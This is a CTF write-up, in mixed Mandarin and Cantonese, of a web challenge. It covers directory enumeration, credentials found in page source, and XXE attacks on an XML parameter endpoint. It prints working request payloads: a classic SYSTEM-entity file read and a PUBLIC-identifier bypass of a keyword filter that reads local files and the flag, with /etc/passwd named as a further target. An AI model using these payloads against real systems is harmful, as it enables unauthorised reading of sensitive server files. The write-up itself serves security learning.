# CTF比赛-web

## Keymaster Secrets

![image-20260405193054828](C:\Users\PC\AppData\Roaming\Typora\typora-user-images\image-20260405193054828.png)

### 第一步信息收集

发现是一个登录页，不知道任何信息，查看源码也看不出来问题，只知道一些根据插件得知的信息。用disearch收集，查看200状态码的网站

```shell
python dirsearch.py -u http://114.66.24.221:44561/ -t 30 -x 404 -o dirsearch_result.xlsx
```

![image-20260405193435521](C:\Users\PC\AppData\Roaming\Typora\typora-user-images\image-20260405193435521.png)

分别是 /api/docs 以及 /robots.txt

打开网站 `https://keymaster.vishwactf.com/robots.txt`

![image-20260405193615860](C:\Users\PC\AppData\Roaming\Typora\typora-user-images\image-20260405193615860.png)

打开网站 `https://keymaster.vishwactf.com/api/docs`

![image-20260405193716175](C:\Users\PC\AppData\Roaming\Typora\typora-user-images\image-20260405193716175.png)



已经确认两件关键事：

#### 1. 题眼接口已经找到

```
POST /rest/keymaster/params
```

而且文档明确写咗：

- XML 会喺服务端解析
- `<value>` 解析后会被存储并回显
- 只强调 **`DOCTYPE` 里包含 `SYSTEM` entities 会被拒绝**

即系后面大概率真系 XML/XXE 方向。

#### 2. 但接口写明要鉴权

文档顶部写得好清楚：

> All endpoints require a valid administrator session cookie unless marked public.

------

`robots.txt` 里最有价值的线索：`/maintenance`

打开网站  `https://keymaster.vishwactf.com/maintenance` 下面是页面内容，无法得出有效信息

![image-20260405194053826](C:\Users\PC\AppData\Roaming\Typora\typora-user-images\image-20260405194053826.png)

查看源码试试，获得账密

![image-20260405194408731](C:\Users\PC\AppData\Roaming\Typora\typora-user-images\image-20260405194408731.png)

### 第二步 找flag

1. #### 登录成功 进入系统

![image-20260405194431745](C:\Users\PC\AppData\Roaming\Typora\typora-user-images\image-20260405194431745.png)

2. #### 打开burp开始抓包看相应

   ![image-20260405194545919](C:\Users\PC\AppData\Roaming\Typora\typora-user-images\image-20260405194545919.png)

##### 将请求送去 Repeater

先发一个**正常 XML**，确认你真有权限。

##### 测试 1：正常参数

```
POST /rest/keymaster/params HTTP/2
Host: keymaster.vishwactf.com
Cookie: 这里放你登录后的cookie
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<parameter>
  <key>test1</key>
  <value>hello</value>
  <type>STRING</type>
</parameter>
```

##### 预期

如果成功，通常会：

- `200` / `201`
- 返回你刚刚存进去的参数
- 或之后 `GET /rest/keymaster/params` 能看到 `test1`

------

##### 然后按这个顺序试测试 DOCTYPE 是否整体可用

##### 测试 2：内部实体

```
POST /rest/keymaster/params HTTP/2
Host: keymaster.vishwactf.com
Cookie: 这里放你登录后的cookie
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE parameter [
  <!ENTITY x "HELLO_ENTITY">
]>
<parameter>
  <key>test2</key>
  <value>&x;</value>
  <type>STRING</type>
</parameter>
```

- 如果成功并回显 

  ```
  HELLO_ENTITY
  ```

  - 说明 **DOCTYPE 没被整体禁用**
  - 题目真系大概率系“只拦 `SYSTEM`”呢类窄补丁

- 如果直接报错

  - 说明 parser policy 更严，要换思路

------

##### 验证 `SYSTEM` 是否真的被拦 

##### 测试 3：经典 XXE

```
POST /rest/keymaster/params HTTP/2
Host: keymaster.vishwactf.com
Cookie: 这里放你登录后的cookie
Content-Type: application/xml

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE parameter [
  <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<parameter>
  <key>test3</key>
  <value>&xxe;</value>
  <type>STRING</type>
</parameter>
```

大概率会被拦，重点睇报错系咪类似：

- `SYSTEM entities are rejected`
- `DOCTYPE not allowed`
- `external entity blocked`

呢句报错好关键。

------

##### 如果只系拦 `SYSTEM`，下一发就试这个

##### 5）试 `PUBLIC` 绕过

有啲题真系只系粗暴拦关键字 `SYSTEM`，但 **`PUBLIC`** 仲可以用。

##### 测试 4：PUBLIC

```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE parameter [
  <!ENTITY xxe PUBLIC "id" "file:////opt/syncope/runtime/.flag">
]>
<parameter>
  <key>test4</key>
  <value>&xxe;</value>
  <type>STRING</type>
</parameter>
```

应该会喺返回值或者后续查询里见到主机名内容。

之后就可以再读：

- `/etc/passwd`
- 再搵 flag 常见位置，例如：
  - `/flag`
  - `/flag.txt`
  - `/app/flag`
  - `/app/flag.txt`
  - `/home/*/flag.txt`

发现不在 寻找flag信息

![image-20260405195017522](C:\Users\PC\AppData\Roaming\Typora\typora-user-images\image-20260405195017522.png)

`/opt/syncope/runtime/.flag` 发现路径，获取旗帜

![image-20260405195120799](C:\Users\PC\AppData\Roaming\Typora\typora-user-images\image-20260405195120799.png)